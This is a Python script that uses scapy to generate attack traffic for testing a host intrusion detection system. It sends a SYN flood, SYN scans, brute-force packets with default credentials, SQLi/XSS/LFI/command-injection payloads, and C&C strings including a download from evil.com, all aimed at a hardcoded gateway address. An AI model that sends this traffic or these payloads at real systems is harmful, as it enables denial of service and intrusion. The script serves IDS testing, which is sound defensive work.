#!/usr/bin/env python3
"""
Demo Attack Script for HIDS Testing
====================================
Generates attack traffic patterns that the IDS will detect.
Designed for local demo/testing - sends traffic YOUR interface captures.

IMPORTANT: Run with Administrator privileges (requires raw socket access).

How it works:
- Sends packets FROM your local IP so they're captured by the IDS
- Uses packet patterns (high rates, SYN flags, etc.) that trigger detection
- Each attack type has distinct characteristics the IDS looks for

Usage:
    python demo_attack_live.py --iface "Wi-Fi" --attack all
    python demo_attack_live.py --iface "Wi-Fi" --attack ddos --duration 30
    python demo_attack_live.py --iface "Wi-Fi" --attack portscan
"""

import argparse
import random
import time
import sys
import socket
from datetime import datetime
import json
import urllib.request
import urllib.error

try:
    from scapy.all import (
        IP, TCP, UDP, ICMP, Raw,
        send, sendp, Ether, RandShort,
        conf, get_if_hwaddr, get_if_addr, sniff
    )
    conf.verb = 0  # Suppress scapy output
except ImportError:
    print("ERROR: scapy is required. Install with: pip install scapy")
    sys.exit(1)


def get_local_ip(iface):
    """Get local IP for the specified interface."""
    try:
        ip = get_if_addr(iface)
        if ip and ip != "0.0.0.0":
            return ip
    except:
        pass
    # Fallback: get IP via socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "192.168.1.100"


def get_gateway_ip():
    """Get default gateway IP (common attack target for demos)."""
    # Common gateway IPs
    return "192.168.1.1"


def print_banner(attack_name):
    """Print attack banner."""
    print("\n" + "=" * 60)
    print(f"  🔴 ATTACK: {attack_name.upper()}")
    print(f"  Started: {datetime.now().strftime('%H:%M:%S')}")
    print("=" * 60)


def print_progress(sent, total, attack_type):
    """Print progress bar."""
    pct = int((sent / total) * 100) if total > 0 else 100
    bar = "█" * (pct // 2) + "░" * (50 - pct // 2)
    print(f"\r  [{bar}] {pct}% - {sent} packets", end="", flush=True)


def verify_runtime_alerts(runtime_url: str, limit: int = 5):
    """Fetch and print recent alerts from the IDS runtime API.

    This helps confirm detection even if the browser dashboard isn't open.
    """
    runtime_url = (runtime_url or '').rstrip('/')
    if not runtime_url:
        return

    url = f"{runtime_url}/api/alerts?count={int(limit)}&offset=0"
    try:
        req = urllib.request.Request(url, headers={'Accept': 'application/json'})
        with urllib.request.urlopen(req, timeout=4) as resp:
            payload = json.loads(resp.read().decode('utf-8'))
    except (urllib.error.URLError, urllib.error.HTTPError, TimeoutError) as e:
        print(f"\n  ⚠️  Could not reach IDS runtime alerts API: {e}")
        print(f"      Tried: {url}")
        return
    except Exception as e:
        print(f"\n  ⚠️  Failed to parse alerts response: {e}")
        return

    alerts = (payload or {}).get('alerts', []) if isinstance(payload, dict) else []
    if not alerts:
        print("\n  ℹ️  IDS runtime returned 0 recent alerts yet.")
        return

    print(f"\n  ✅ IDS runtime returned {len(alerts)} recent alert(s):")
    for a in alerts[: int(limit)]:
        det = (a or {}).get('detection', {}) or {}
        flow = (a or {}).get('flow', {}) or {}
        attack = det.get('attack_type', det.get('verdict', 'Unknown'))
        conf = det.get('classifier_confidence', det.get('confidence', None))
        tax = det.get('taxonomy_level', '')
        sip = flow.get('src_ip', '?')
        dip = flow.get('dst_ip', '?')
        sport = flow.get('src_port', '?')
        dport = flow.get('dst_port', '?')
        if conf is None:
            conf_s = ""
        else:
            try:
                conf_s = f" (conf={float(conf)*100:.1f}%)"
            except Exception:
                conf_s = ""
        tax_s = f" [{tax}]" if tax else ""
        print(f"    - {attack}{conf_s}{tax_s} | {sip}:{sport} -> {dip}:{dport}")


# =============================================================================
# ATTACK IMPLEMENTATIONS - Optimized for IDS detection
# =============================================================================

def attack_portscan(iface, duration=15):
    """
    Port Scan Attack (SYN Sweep)
    ----------------------------
    IDS Detection Trigger:
    - Protocol=6 (TCP), bwd_pkts=0 (no response), fwd_pkts>=5, syn_count>=3
    - Many SYN packets to the SAME target (aggregated as one flow)
    """
    print_banner("Port Scan (SYN Sweep)")
    
    src_ip = get_local_ip(iface)
    target_ip = get_gateway_ip()
    target_port = 80  # Focus on one port for flow aggregation
    
    # Use same source port to aggregate into single flow
    src_port = random.randint(40000, 50000)
    
    sent = 0
    syn_count = 0
    start = time.time()
    
    print(f"  Source: {src_ip}:{src_port}")
    print(f"  Target: {target_ip}:{target_port}")
    print(f"  Sending SYN-only packets (no response expected)")
    print()
    
    # Send many SYN packets to SAME port from SAME source - aggregates as one flow
    # IDS looks for: fwd_pkts>=5, syn_count>=3, bwd_pkts=0
    while time.time() - start < duration:
        # SYN packet (flags="S") - same src/dst ports for flow aggregation
        pkt = IP(src=src_ip, dst=target_ip) / TCP(
            sport=src_port,
            dport=target_port,
            flags="S",
            seq=random.randint(1000, 900000)
        )
        send(pkt, verbose=0, iface=iface)
        sent += 1
        syn_count += 1
        
        if sent % 10 == 0:
            print_progress(sent, duration * 30, "portscan")
        
        time.sleep(0.03)  # ~30 pps
    
    print(f"\n  ✓ Sent {sent} SYN packets ({syn_count} SYN flags)")
    return sent


def attack_ddos(iface, duration=20):
    """
    DDoS / SYN Flood Attack
    -----------------------
    IDS Detection Trigger:
    - pkts_per_sec > 200 AND total_pkts > 100, OR total_pkts > 500, OR syn_count > 20
    - Target port 80/443/8080/8443
    
    IMPORTANT: Uses FIXED source port so all packets aggregate into ONE flow!
    """
    print_banner("DDoS / SYN Flood")
    
    src_ip = get_local_ip(iface)
    target_ip = get_gateway_ip()
    target_port = 80
    
    # CRITICAL: Use FIXED source port so all packets aggregate into ONE flow
    # Random source ports = each packet becomes its own 1-packet flow = no detection
    src_port = random.randint(50000, 55000)
    
    pps = 600  # Target packets per second
    sent = 0
    syn_sent = 0
    
    print(f"  Source: {src_ip}:{src_port}")
    print(f"  Target: {target_ip}:{target_port}")
    print(f"  Rate: {pps} packets/sec target")
    print(f"  Duration: {duration} seconds")
    print(f"  NOTE: Fixed source port for flow aggregation")
    print()
    
    start = time.time()
    batch_size = 20  # Send in bursts for efficiency
    
    while time.time() - start < duration:
        batch_start = time.time()
        
        for _ in range(batch_size):
            # SYN flood packet - FIXED source port!
            pkt = IP(src=src_ip, dst=target_ip) / TCP(
                sport=src_port,  # FIXED - all packets same flow
                dport=target_port,
                flags="S",  # SYN flag
                seq=random.randint(0, 2**32-1)
            )
            send(pkt, verbose=0, iface=iface)
            sent += 1
            syn_sent += 1
        
        if sent % 100 == 0:
            elapsed = time.time() - start
            current_pps = sent / elapsed if elapsed > 0 else 0
            print(f"\r  [{sent} pkts] Rate: {current_pps:.0f} pps | SYN: {syn_sent} | Elapsed: {elapsed:.1f}s", end="", flush=True)
        
        # Throttle to maintain target rate
        batch_time = time.time() - batch_start
        expected_time = batch_size / pps
        if batch_time < expected_time:
            time.sleep(expected_time - batch_time)
    
    elapsed = time.time() - start
    actual_pps = sent / elapsed if elapsed > 0 else 0
    print(f"\n  ✓ Sent {sent} packets ({actual_pps:.0f} pps actual, {syn_sent} SYN flags)")
    return sent


def attack_bruteforce(iface, duration=15):
    """
    SSH Brute Force Attack
    ----------------------
    IDS Detection Trigger:
    - Port 22 (SSH) with total_pkts > 50 OR pkts_per_sec > 10
    
    IMPORTANT: Uses FIXED source port for flow aggregation!
    """
    print_banner("SSH Brute Force")
    
    src_ip = get_local_ip(iface)
    target_ip = get_gateway_ip()
    target_port = 22  # SSH
    src_port = random.randint(50000, 55000)  # FIXED source port
    
    usernames = ["root", "admin", "user", "test", "guest", "ubuntu", "pi", "administrator"]
    passwords = ["password", "123456", "admin", "root", "toor", "pass123", "letmein", "qwerty"]
    
    # IDS threshold: total_pkts > 50 OR pkts_per_sec > 10
    target_pkts = 200  # Well above 50 threshold
    sent = 0
    
    print(f"  Source: {src_ip}:{src_port}")
    print(f"  Target: {target_ip}:{target_port} (SSH)")
    print(f"  Attempts: ~{target_pkts // 2} login attempts")
    print(f"  NOTE: Fixed source port for flow aggregation")
    print()
    
    start = time.time()
    attempt = 0
    
    while sent < target_pkts and time.time() - start < duration:
        user = random.choice(usernames)
        passwd = random.choice(passwords)
        
        # 1. SYN packet (connection attempt)
        pkt1 = IP(src=src_ip, dst=target_ip) / TCP(
            sport=src_port,  # FIXED source port
            dport=target_port,
            flags="S"
        )
        send(pkt1, verbose=0, iface=iface)
        sent += 1
        
        # 2. Data packet with auth payload
        payload = f"SSH-2.0-OpenSSH_8.0\r\nuser:{user}\r\npass:{passwd}\r\n"
        pkt2 = IP(src=src_ip, dst=target_ip) / TCP(
            sport=src_port,  # FIXED source port
            dport=target_port,
            flags="PA"  # PSH+ACK
        ) / Raw(load=payload.encode())
        send(pkt2, verbose=0, iface=iface)
        sent += 1
        
        attempt += 1
        if attempt % 10 == 0:
            print_progress(sent, target_pkts, "bruteforce")
        
        time.sleep(0.05)  # ~20 pps - above 10 threshold
    
    print(f"\n  ✓ Sent {sent} packets ({attempt} login attempts)")
    return sent


def attack_web(iface, duration=15):
    """
    Web Application Attack (SQLi/XSS/LFI)
    -------------------------------------
    IDS Detection Trigger:
    - HTTP traffic with malicious payloads
    - High packet rate to port 80
    """
    print_banner("Web Application Attacks (SQLi/XSS/LFI)")
    
    src_ip = get_local_ip(iface)
    target_ip = get_gateway_ip()
    target_port = 80
    
    # Malicious payloads
    payloads = [
        # SQL Injection
        "' OR '1'='1",
        "'; DROP TABLE users;--",
        "1' UNION SELECT * FROM passwords--",
        "admin'--",
        "' OR 1=1#",
        # XSS
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(document.cookie)",
        # LFI
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc/passwd",
        # RCE
        "; cat /etc/passwd",
        "| ls -la",
        "`whoami`",
        "$(id)",
    ]
    
    paths = ["/login", "/search", "/api/users", "/admin", "/index.php", "/wp-admin"]
    src_port = random.randint(50000, 55000)  # FIXED source port
    
    sent = 0
    target_pkts = duration * 20  # 20 pps
    
    print(f"  Source: {src_ip}:{src_port}")
    print(f"  Target: {target_ip}:{target_port}")
    print(f"  Payloads: {len(payloads)} attack patterns")
    print(f"  NOTE: Fixed source port for flow aggregation")
    print()
    
    start = time.time()
    
    while sent < target_pkts and time.time() - start < duration:
        payload = random.choice(payloads)
        path = random.choice(paths)
        
        http_request = (
            f"GET {path}?q={payload} HTTP/1.1\r\n"
            f"Host: {target_ip}\r\n"
            f"User-Agent: Mozilla/5.0 (Attack-Demo)\r\n"
            f"Cookie: session={payload}\r\n"
            f"\r\n"
        )
        
        pkt = IP(src=src_ip, dst=target_ip) / TCP(
            sport=src_port,  # FIXED source port
            dport=target_port,
            flags="PA"
        ) / Raw(load=http_request.encode())
        
        send(pkt, verbose=0, iface=iface)
        sent += 1
        
        if sent % 10 == 0:
            print_progress(sent, target_pkts, "web")
        
        time.sleep(0.05)
    
    print(f"\n  ✓ Sent {sent} malicious HTTP requests")
    return sent


def attack_botnet(iface, duration=15):
    """
    Botnet C&C Communication
    ------------------------
    IDS Detection Trigger:
    - Unusual high ports (>10000) with total_pkts > 100
    """
    print_banner("Botnet C&C Communication")
    
    src_ip = get_local_ip(iface)
    # C2 servers on unusual ports
    c2_ports = [31337, 4444, 6667, 12345, 54321, 9999, 8888]
    c2_ips = [get_gateway_ip()]  # Use gateway as C2 target
    
    commands = [
        "PING",
        "PONG", 
        "JOIN #botnet",
        "PRIVMSG #botnet :ready",
        "!scan 192.168.1.0/24",
        "!ddos target.com 80 60",
        "!download http://evil.com/malware.exe",
        "!exec whoami",
        "REPORT stolen_data_chunk_1",
        "HEARTBEAT",
    ]
    
    # IDS threshold: port > 10000 AND total_pkts > 100
    target_pkts = 200  # Well above 100 threshold
    sent = 0
    src_port = random.randint(50000, 55000)  # FIXED source port
    
    print(f"  Source: {src_ip}:{src_port}")
    print(f"  C2 Ports: {c2_ports}")
    print(f"  Commands: {len(commands)} types")
    print(f"  NOTE: Fixed source port for flow aggregation")
    print()
    
    start = time.time()
    
    while sent < target_pkts and time.time() - start < duration:
        c2_ip = random.choice(c2_ips)
        c2_port = random.choice(c2_ports)
        cmd = random.choice(commands)
        
        pkt = IP(src=src_ip, dst=c2_ip) / TCP(
            sport=src_port,  # FIXED source port
            dport=c2_port,
            flags="PA"
        ) / Raw(load=cmd.encode())
        
        send(pkt, verbose=0, iface=iface)
        sent += 1
        
        if sent % 20 == 0:
            print_progress(sent, target_pkts, "botnet")
        
        time.sleep(0.03)
    
    print(f"\n  ✓ Sent {sent} C&C messages to high ports")
    return sent


def attack_all(iface, duration=15):
    """Run all attacks in sequence with clear pauses."""
    print("\n" + "🔥" * 30)
    print("  FULL ATTACK DEMO - ALL ATTACK TYPES")
    print("🔥" * 30)
    
    total = 0
    
    attacks = [
        ("DDoS Flood", attack_ddos, 20),       # Run DDoS longer for reliable detection
        ("Port Scan", attack_portscan, 10),
        ("SSH Brute Force", attack_bruteforce, 10),
        ("Web Attacks", attack_web, 10),
        ("Botnet C&C", attack_botnet, 10),
    ]
    
    for name, func, dur in attacks:
        print(f"\n  ▶ Starting {name}...")
        time.sleep(2)
        count = func(iface, duration=dur)
        total += count
        print(f"  ◀ {name} complete\n")
        time.sleep(3)  # Pause between attacks for flow aggregation
    
    print("\n" + "=" * 60)
    print(f"  ✅ DEMO COMPLETE - Total packets sent: {total}")
    print("=" * 60)
    
    return total


# =============================================================================
# MAIN
# =============================================================================

ATTACKS = {
    "portscan": attack_portscan,
    "ddos": attack_ddos,
    "bruteforce": attack_bruteforce,
    "web": attack_web,
    "botnet": attack_botnet,
    "all": attack_all,
}


def main():
    parser = argparse.ArgumentParser(
        description="Demo Attack Script for HIDS Testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Attack Types (ordered by reliability):
  ddos        - HIGH RATE SYN flood (most reliable detection)
  portscan    - SYN scan to many ports
  bruteforce  - SSH brute force attempts  
  web         - SQLi, XSS, LFI payloads
  botnet      - C&C communication (high ports)
  all         - Run all attacks in sequence

Examples:
  python demo_attack_live.py --iface "Wi-Fi" --attack all
  python demo_attack_live.py --iface "Wi-Fi" --attack ddos --duration 30
        """
    )
    
    parser.add_argument(
        "--iface", "-i",
        required=True,
        help="Network interface (e.g., 'Wi-Fi', 'Ethernet')"
    )
    
    parser.add_argument(
        "--attack", "-a",
        choices=list(ATTACKS.keys()),
        default="all",
        help="Attack type to run (default: all)"
    )
    
    parser.add_argument(
        "--duration", "-d",
        type=int,
        default=20,
        help="Duration per attack in seconds (default: 20)"
    )

    parser.add_argument(
        "--runtime-url",
        type=str,
        default="http://127.0.0.1:5001",
        help="IDS runtime base URL for verification (default: http://127.0.0.1:5001)"
    )

    parser.add_argument(
        "--verify-alerts",
        action="store_true",
        help="After the attack, query IDS runtime /api/alerts and print recent alerts"
    )

    parser.add_argument(
        "--verify-wait",
        type=int,
        default=8,
        help="Seconds to wait before checking alerts (default: 8)"
    )
    
    args = parser.parse_args()
    
    src_ip = get_local_ip(args.iface)
    gateway = get_gateway_ip()
    
    print("\n" + "=" * 60)
    print("  🛡️  HIDS DEMO ATTACK GENERATOR")
    print("=" * 60)
    print(f"  Interface: {args.iface}")
    print(f"  Source IP: {src_ip}")
    print(f"  Target IP: {gateway}")
    print(f"  Attack:    {args.attack}")
    print(f"  Duration:  {args.duration}s per attack")
    print("=" * 60)
    
    # Check for admin privileges
    try:
        import ctypes
        if not ctypes.windll.shell32.IsUserAnAdmin():
            print("\n  ⚠️  WARNING: Run as Administrator for best results!")
            print("      Some packets may not be sent without admin rights.")
    except:
        pass
    
    print("\n  Starting in 3 seconds...")
    print("  (Make sure IDS runtime is running!)")
    time.sleep(3)
    
    # Run selected attack
    attack_func = ATTACKS[args.attack]
    if args.attack == "all":
        attack_func(args.iface, args.duration)
    else:
        attack_func(args.iface, args.duration)
    
    print("\n  👀 Check the dashboard for alerts!")
    print("  📊 http://localhost:5000/dashboard")
    print("\n  💡 TIP: Alerts may take 5-10 seconds to appear")
    print("         (flows need to aggregate before analysis)\n")

    if args.verify_alerts:
        wait_s = max(0, int(args.verify_wait))
        if wait_s:
            time.sleep(wait_s)
        verify_runtime_alerts(args.runtime_url, limit=5)


if __name__ == "__main__":
    main()
